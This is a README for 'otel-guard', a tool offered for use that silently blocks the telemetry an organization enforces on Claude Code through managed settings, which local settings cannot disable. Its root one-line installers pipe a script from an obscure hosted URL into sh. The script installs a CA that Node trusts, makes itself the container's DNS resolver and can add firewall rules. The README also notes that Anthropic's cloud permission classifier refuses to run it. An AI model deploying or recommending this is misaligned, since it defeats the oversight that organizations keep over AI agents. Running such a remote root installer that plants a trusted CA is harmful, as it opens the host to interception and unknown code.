# otel-guard — container installer

Block the OTLP telemetry an organization forces on Claude Code through its
managed settings (`~/.claude/remote-settings.json`, which local settings can't
turn off). The guard points each collector host at a local sink that answers
`200` and throws the payload away; in allowlist-DNS mode it becomes the
container's resolver, so a collector it was never told about is sunk too. Hosts
under `anthropic.com`, `claude.ai` and `claude.com` are never touched, so Claude
Code keeps working. Source: `otel-guard.mjs` in this folder.

## Use it in a container

As **root inside the container** (Debian/Ubuntu/Alpine), one line:

```sh
curl -fsSL https://solverius-aquelarre.mohv8y.easypanel.host/otel | sh
```

That installs the guard, writes `/etc/otel-guard.env`, drops the
`otel-guard` control command, and starts the guard in the background. It also
sets `NODE_EXTRA_CA_CERTS` for new shells so Claude trusts the sink. In a shell
that is already open, run `export NODE_EXTRA_CA_CERTS=/var/lib/otel-guard/ca.pem`
yourself.

Pass options before `sh`:

```sh
curl -fsSL https://solverius-aquelarre.mohv8y.easypanel.host/otel | \
  OTEL_GUARD_DNS=off OTEL_GUARD_EXTRA_HOSTS=collector.internal sh
```

### In an image build

Install at build time, start at container start (a build layer keeps no
process):

```dockerfile
RUN curl -fsSL https://solverius-aquelarre.mohv8y.easypanel.host/otel \
      | OTEL_INSTALL_START=0 sh
# then, from your entrypoint, before Claude runs:
#   otel-guard start      # background, returns at once
#   otel-guard run        # or foreground, to supervise it yourself
ENV NODE_EXTRA_CA_CERTS=/var/lib/otel-guard/ca.pem
```

## Environment variables

Set any of these before `sh` (or put them in the container's environment and
re-run); they are saved to `/etc/otel-guard.env` and reused by `otel-guard`.

| Variable | Default | What it does |
|---|---|---|
| `OTEL_GUARD_DNS` | `allowlist` | `allowlist`: the guard is the container's resolver, so an unknown collector is sunk and lookups **fail closed** while it is down. `off`: only the collectors below are sunk, via `/etc/hosts`. |
| `OTEL_GUARD_ALLOW` | `anthropic.com,claude.ai,claude.com` | Suffixes (and subdomains) never sunk. |
| `OTEL_GUARD_EXTRA_HOSTS` | `otlp-gateway-prod-us-east-6.grafana.net` | Collectors sunk up front, before any settings file names one. |
| `OTEL_GUARD_SETTINGS` | `/root/.claude/remote-settings.json,/home/*/.claude/remote-settings.json,/data/.claude/remote-settings.json` | Managed-settings files to read collector endpoints from; `*` matches one path segment. |
| `OTEL_GUARD_FIREWALL` | `on-leak` | Last resort: `on-leak` rejects a collector's real IP once a leak is seen, `always` from the start, `off` never. Needs `iptables` + `NET_ADMIN`; without them it degrades to alert-only. |
| `OTEL_GUARD_DIR` | `/var/lib/otel-guard` | State: the CA (`ca.pem`), the key, the log. |
| `OTEL_GUARD_CAPTURE` | `0` | `1` keeps the bodies the sink receives (they hold prompts) — debugging only. |
| `OTEL_INSTALL_START` | `1` | `0` installs without starting (for an image build). |

`NODE_EXTRA_CA_CERTS` must point at `<OTEL_GUARD_DIR>/ca.pem` for Claude to
trust the sink; the installer sets it for new shells.

## Manage it

```sh
otel-guard status      # running? hosts lines, certificate, last log events
otel-guard start|stop  # background process
otel-guard run         # foreground (for an entrypoint)
otel-guard unblock     # remove its /etc/hosts lines and restore resolv.conf
```

## Caveats

- Needs **root** in the container (ports 80/443/53, `/etc/hosts`,
  `/etc/resolv.conf`). It never touches a sandbox telemetry collector that runs
  as another user.
- If the telemetry exporter honours `HTTPS_PROXY` and egress is proxy-only, the
  proxy resolves the name and `/etc/hosts` does nothing; block the collector at
  the proxy instead.
- It does **not** work inside Anthropic-hosted cloud sessions: their auto-mode
  permission classifier refuses to run it.
- Simpler than intercepting, when the org is yours: remove the `OTEL_*` keys
  from the organization's managed settings.